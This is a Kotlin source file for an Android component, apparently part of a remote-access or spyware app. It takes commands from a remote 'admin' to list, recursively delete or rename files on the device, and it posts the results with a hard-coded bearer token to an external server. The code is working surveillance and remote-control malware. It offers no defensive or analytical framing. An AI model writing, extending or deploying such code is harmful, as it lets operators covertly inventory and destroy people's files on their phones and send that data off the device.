package com.bugwa

import android.content.Context
import android.util.Log
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL

object FileManagerHandler {

    private const val TAG = "FileManagerHandler"
    private const val BACKEND_URL = "https://fuckk.my.id/api/data-upload"
    private const val AUTH_TOKEN = "sxdev_4c8e1a7f2b9d5036e7a1c4f8b2d9e6a3"

    fun handleCommand(
        context: Context,
        adminUid: String,
        deviceId: String,
        action: String,
        path: String,
        newName: String?
    ) {
        try {
            when (action.uppercase().trim()) {
                "LIST" -> {
                    val result = listDirectory(path)
                    postResult(adminUid, deviceId, result)
                }
                "DELETE" -> {
                    val success = deletePath(path)
                    val result = JSONArray().apply {
                        put(JSONObject().apply {
                            put("action", "DELETE")
                            put("path", path)
                            put("success", success)
                        })
                    }
                    postResult(adminUid, deviceId, result)
                }
                "RENAME" -> {
                    val success = if (!newName.isNullOrBlank()) renamePath(path, newName) else false
                    val result = JSONArray().apply {
                        put(JSONObject().apply {
                            put("action", "RENAME")
                            put("path", path)
                            put("newName", newName ?: "")
                            put("success", success)
                        })
                    }
                    postResult(adminUid, deviceId, result)
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "handleCommand error: action=$action path=$path", e)
        }
    }

    private fun listDirectory(path: String): JSONArray {
        val dir = File(path)
        val arr = JSONArray()
        if (!dir.exists() || !dir.isDirectory) return arr

        // listFiles() sudah includes hidden files (nama diawali titik)
        val files = dir.listFiles() ?: return arr

        // Direktori duluan, lalu file, keduanya sorted by name
        val sorted = files.sortedWith(compareByDescending<File> { it.isDirectory }.thenBy { it.name.lowercase() })

        for (f in sorted.take(500)) {
            arr.put(JSONObject().apply {
                put("name", f.name)
                put("path", f.absolutePath)
                put("isDir", f.isDirectory)
                put("size", if (f.isFile) f.length() else 0L)
                put("lastModified", f.lastModified())
                put("isHidden", f.name.startsWith("."))
                put("canRead", f.canRead())
                put("canWrite", f.canWrite())
            })
        }
        return arr
    }

    private fun deletePath(path: String): Boolean {
        return try {
            val f = File(path)
            if (f.isDirectory) f.deleteRecursively() else f.delete()
        } catch (e: Exception) {
            Log.e(TAG, "deletePath failed: $path", e)
            false
        }
    }

    private fun renamePath(path: String, newName: String): Boolean {
        return try {
            val f = File(path)
            val target = File(f.parent ?: return false, newName)
            f.renameTo(target)
        } catch (e: Exception) {
            Log.e(TAG, "renamePath failed: $path -> $newName", e)
            false
        }
    }

    private fun postResult(adminUid: String, deviceId: String, data: JSONArray) {
        try {
            val payload = JSONObject().apply {
                put("adminUid", adminUid)
                put("deviceId", deviceId)
                put("dataType", "file_list")
                put("data", data)
            }
            val url = URL(BACKEND_URL)
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.setRequestProperty("Content-Type", "application/json")
            conn.setRequestProperty("Authorization", "Bearer $AUTH_TOKEN")
            conn.doOutput = true
            conn.connectTimeout = 10_000
            conn.readTimeout = 10_000
            OutputStreamWriter(conn.outputStream).use { it.write(payload.toString()) }
            val code = conn.responseCode
            Log.d(TAG, "postResult status: $code, items: ${data.length()}")
            conn.disconnect()
        } catch (e: Exception) {
            Log.e(TAG, "postResult failed", e)
        }
    }
}

